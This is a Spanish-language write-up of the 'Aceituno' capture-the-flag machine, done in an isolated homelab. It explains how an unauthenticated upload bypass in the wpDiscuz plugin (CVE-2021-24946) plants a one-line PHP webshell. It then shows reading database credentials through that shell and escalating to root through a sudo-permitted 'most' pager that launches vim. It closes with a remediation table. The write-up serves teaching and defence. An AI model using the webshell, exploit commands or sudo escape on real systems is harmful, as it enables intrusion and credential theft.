# Aceituno — The Hacker Labs

> **Linux (Debian 12) · Dificultad: Media**
> Técnicas: fingerprinting WordPress · RCE no autenticada en plugin (CVE-2021-24946) · post-explotación en BD · GTFOBins `most` → root

Máquina resuelta en homelab VMware aislado. Este write-up **no contiene flags** y omite el valor exacto de las contraseñas encontradas: prioriza el *porqué* de cada paso.

---

## 0. Resumen

Un WordPress con un plugin de comentarios vulnerable permite subir una webshell sin autenticarse. Una vez dentro como `www-data`, las credenciales de la base de datos NO abren la cuenta del sistema — un giro clásico: la pass real está en una **tabla no estándar** creada por el autor del CTF. Con esa credencial se entra por SSH y se escala a root abusando de un `most` con `NOPASSWD`:

```
Recon → WordPress → wpDiscuz 7.0.4 → RCE (upload bypass)
   → www-data → wp-config.php (trampa) → tabla oculta en la BD
   → SSH como usuario → sudo most → ROOT
```

Lo didáctico es doble: **(a)** una RCE *unauthenticated* en un plugin "benigno" de comentarios, y **(b)** que un **pager** con sudo también es un escape a root, igual que `less` o `vi`, aunque no tenga el `!` tradicional.

---

## 1. Reconocimiento

```bash
sudo nmap -p- --open -sS --min-rate 5000 -n -Pn 192.168.20.133
```

```
22/tcp   open  ssh     OpenSSH 9.2p1 Debian
80/tcp   open  http    Apache 2.4.59 + WordPress 6.5.2
443/tcp  open  http    Apache default page (señuelo)
3306/tcp open  mysql   MariaDB 10.11.6
```

El 443 es la página por defecto de Apache — el WP vive en el 80. 3306 expuesto es raro y lo guardamos como nota: si saco creds de BD podré conectarme directo desde Kali.

Al pedir la raíz con `curl`, todos los enlaces internos apuntan a un **vhost** (`aceituno.thl`), no a la IP. Lo añado a `/etc/hosts` para que WP responda bien:

```bash
echo "192.168.20.133 aceituno.thl" | sudo tee -a /etc/hosts
```

> 💡 **Lección:** si una web enlaza a un dominio que no resuelve, casi siempre es un vhost. `siteurl` en la BD de WP suele ser el culpable. Trabajar sin ese `/etc/hosts` lleva a 404 y comportamientos raros.

---

## 2. Enumeración de WordPress

En la portada descubro tres cosas útiles con un simple `curl`:

- Un post con comentarios activos: `/2024/04/23/hola-mundo/` (el típico "Hola mundo").
- El autor: `aceituno`.
- `wp-sitemap.xml` referenciado pero vacío.

**Lo crítico es qué plugin usa para los comentarios.** Lo confirmo pidiendo el `readme.txt` del plugin — WordPress deja estos ficheros accesibles por defecto:

```bash
curl -s http://aceituno.thl/wp-content/plugins/wpdiscuz/readme.txt | head
# Stable tag: 7.0.4
```

**wpDiscuz 7.0.4** → vulnerable a **CVE-2021-24946** (upload arbitrario no autenticado → RCE). Exploit público: `Exploit-DB 49967`.

> 💡 **Lección:** `wp-content/plugins/<nombre>/readme.txt` es un chivatazo público casi siempre desprotegido. Antes de lanzar `wpscan` en modo agresivo, un `curl` directo a los readme de los plugins sospechosos es diez veces más rápido.

---

## 3. Acceso inicial: RCE vía wpDiscuz

### Mecanismo de la vulnerabilidad

El plugin ofrece **adjuntar imágenes en los comentarios**. El upload se hace contra `admin-ajax.php?action=wmuUploadFiles` y valida el tipo por:

1. El `Content-Type` del multipart (declarado por el cliente → se puede falsear).
2. Los **magic bytes** al inicio del fichero.

**No valida la extensión real.** Se puede subir un `shell.php` cuyo contenido empiece por `GIF89a;` y el servidor lo acepta como "imagen". PHP, al ejecutarlo, ignora esa cabecera porque no es código PHP y procesa el `<?php ... ?>` siguiente.

El atacante solo necesita dos valores que están **embebidos en el HTML del post**:
- `wmuSecurity` (nonce de la acción).
- `wc_post_id` (ID del post).

Un GET al post los expone. No hace falta login. **Clásico fallo de "valido que parezca imagen pero no restrinjo la extensión del destino"**.

### Explotación

```bash
python3 49967.py -u http://aceituno.thl -p /2024/04/23/hola-mundo/
# [+] Upload Success... Webshell path: http://aceituno.thl/wp-content/uploads/2026/11/<random>.php
```

La webshell inyectada es mínima: `<?php system($_GET['cmd']); ?>`.

```bash
curl -s "$SHELL?cmd=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Ya tenemos **ejecución remota como `www-data`**.

> ⚠️ Cuando lances el exploit, hazlo contra el **vhost** (`aceituno.thl`), no contra la IP, o WordPress responderá con una redirección y el parseo de `wmuSecurity` fallará.

---

## 4. Loot y el giro de la base de datos

Primera parada obligatoria: `wp-config.php`.

```bash
curl -sG "$SHELL" --data-urlencode "cmd=find / -name wp-config.php 2>/dev/null"
# /var/www/html/wordpress/wp-config.php

curl -sG "$SHELL" --data-urlencode "cmd=grep -E 'DB_' /var/www/html/wordpress/wp-config.php"
```

Obtengo:
- `DB_USER` = `wp_user`
- `DB_PASSWORD` = `********` *(valor omitido — lo llamaré `WP_DB_PASS`)*

La tentación natural es probar `aceituno:WP_DB_PASS` por SSH. **No funciona.** Es la primera trampa: asumir que la credencial más obvia se reusa.

### El hallazgo

Como tengo acceso a la BD con esas credenciales, enumero las tablas:

```bash
mysql -u wp_user -pWP_DB_PASS wordpress -e 'SHOW TABLES;'
```

Entre las habituales `wp_*` aparece una tabla rara:

```
pelopicopata
```

No es de WordPress. Un `SELECT * FROM pelopicopata` devuelve una fila con `usuario` y `contraseña`. El password **sí** funciona para SSH como `aceituno`.

> 💡 **Lección:** `SHOW TABLES` **siempre** después de obtener acceso a una BD de aplicación. Las tablas custom no previstas son chivatos de secretos: migraciones a medio hacer, backups, flags, credenciales extras.

---

## 5. User access

```bash
ssh aceituno@192.168.20.133
# pass: *** (recuperada de la tabla oculta)
```

`cat ~/user.txt` → ✅ (valor omitido).

Antes de escalar, el reflejo:

```bash
sudo -l
```

```
(root) NOPASSWD: /usr/bin/most
```

Un pager permitido como root sin contraseña.

---

## 6. Escalada: `most` + GTFOBins

`most` es un paginador (como `less`). Normalmente la ruta de GTFOBins es la tecla `!` para spawnear shell, pero **esta versión no la tiene**: la ayuda interna (`H` dentro de most) solo lista `E` (edit) y `Ctrl-X Ctrl-F` (abrir otro fichero).

Dos caminos, los dos válidos:

### 6a. Lectura directa (flag sin shell)

Como `sudo most` se ejecuta **como root**, el binario puede abrir cualquier fichero. Desde dentro:

```
Ctrl-X  Ctrl-F     → "Find file:"
Ctrl-U             → borrar la ruta preseleccionada (/etc/)
/root/root.txt     → Enter
```

Y `root.txt` aparece en pantalla. Técnicamente ya "has llegado" aunque no tengas shell — para propósitos de la flag es suficiente.

### 6b. Shell root completa (vía `E`)

`E` dentro de `most` lanza el editor (`$EDITOR`, o el por defecto del sistema: en Debian 12 es `/usr/bin/editor` → alternatives → **`vim`**). Como `most` corre como root, el editor **hereda esas credenciales**.

Pasar `EDITOR` a `sudo` falla (`sudo: sorry, you are not allowed to set the following environment variables: EDITOR`): la lista `env_keep` del sudoers no lo incluye. **No hace falta** — el vim por defecto ya nos sirve.

```
sudo most /etc/profile
E               → vim como root
:!bash          → Enter
```

```
# id
uid=0(root) gid=0(root)
```

Y `cat /root/root.txt` → ✅.

> 💡 **Lección:** cualquier pager, editor o intérprete con `NOPASSWD` sobre sudo es una cuenta de root escondida. **No basta con que no tenga `!`**: casi todos permiten al menos abrir otro fichero (lectura arbitraria) o llamar a su `$EDITOR`.

---

## 7. Observaciones adicionales

- `~root/.bash_history → /dev/null` y `~root/.mysql_history → /dev/null`: el autor del CTF anuló la historia de root. En un engagement real, enlaces simbólicos a `/dev/null` en `.bash_history` son un **indicador de cover-your-tracks** por parte de un adversario.
- El hash de root en `/etc/shadow` usa **yescrypt** (`$y$j9T$...`), el algoritmo por defecto en Debian 12. Resistente a diccionarios rápidos; no se intenta crackear.
- MariaDB en 3306 expuesta externamente no abre entrada desde fuera (solo `wp_user` existe y sus privilegios no ayudan), pero es ruido innecesario — debería bindear 127.0.0.1.

---

## 8. Remediación

| # | Problema | Corrección |
|---|---|---|
| 1 | wpDiscuz 7.0.4 vulnerable a upload bypass | Actualizar a ≥ 7.0.5. Validar MIME con `finfo_file` sobre el contenido **real**, no sobre la cabecera + magic bytes |
| 2 | `/wp-content/uploads` ejecuta PHP | `.htaccess` con `<FilesMatch "\.(php|phtml)$"> Deny from all </FilesMatch>` o config Apache análoga |
| 3 | Credenciales de usuario en tabla custom de la BD | No usar la BD de la aplicación como almacén de secretos del sistema. Vault, KeePass o gestor dedicado |
| 4 | `wp_user` tiene permisos excesivos (SHOW TABLES, SELECT en tablas no WP) | `GRANT SELECT,INSERT,UPDATE,DELETE ON wordpress.wp_*` únicamente |
| 5 | `sudo NOPASSWD: /usr/bin/most` | Eliminar. Pagers y editores **siempre** permiten escape. Si hace falta leer un fichero concreto como root, `sudo cat <ruta-fija>` con `Cmnd_Alias` |
| 6 | MariaDB en 0.0.0.0 | `bind-address=127.0.0.1` en `my.cnf` |
| 7 | `readme.txt` de plugins accesibles | Bloquear patrones `readme*`, `changelog*` en Apache |

**Defensa en profundidad:** cada eslabón solo da parte del camino. Romper **uno** (actualizar plugin, o endurecer uploads, o quitar el NOPASSWD, o no almacenar la pass en la BD) corta la cadena entera.

---

## 9. Conclusión

Aceituno es un clásico de "cadena realista": un plugin sin actualizar, mala higiene de credenciales y un `sudo` demasiado permisivo. Ningún exploit exótico. Lo que premia es la **enumeración** tras cada salto — y el reflejo de no asumir que la credencial más obvia se reusa.

---

## Certificado

*(Añadir aquí el certificado emitido por The Hacker Labs cuando lo guardes.)*
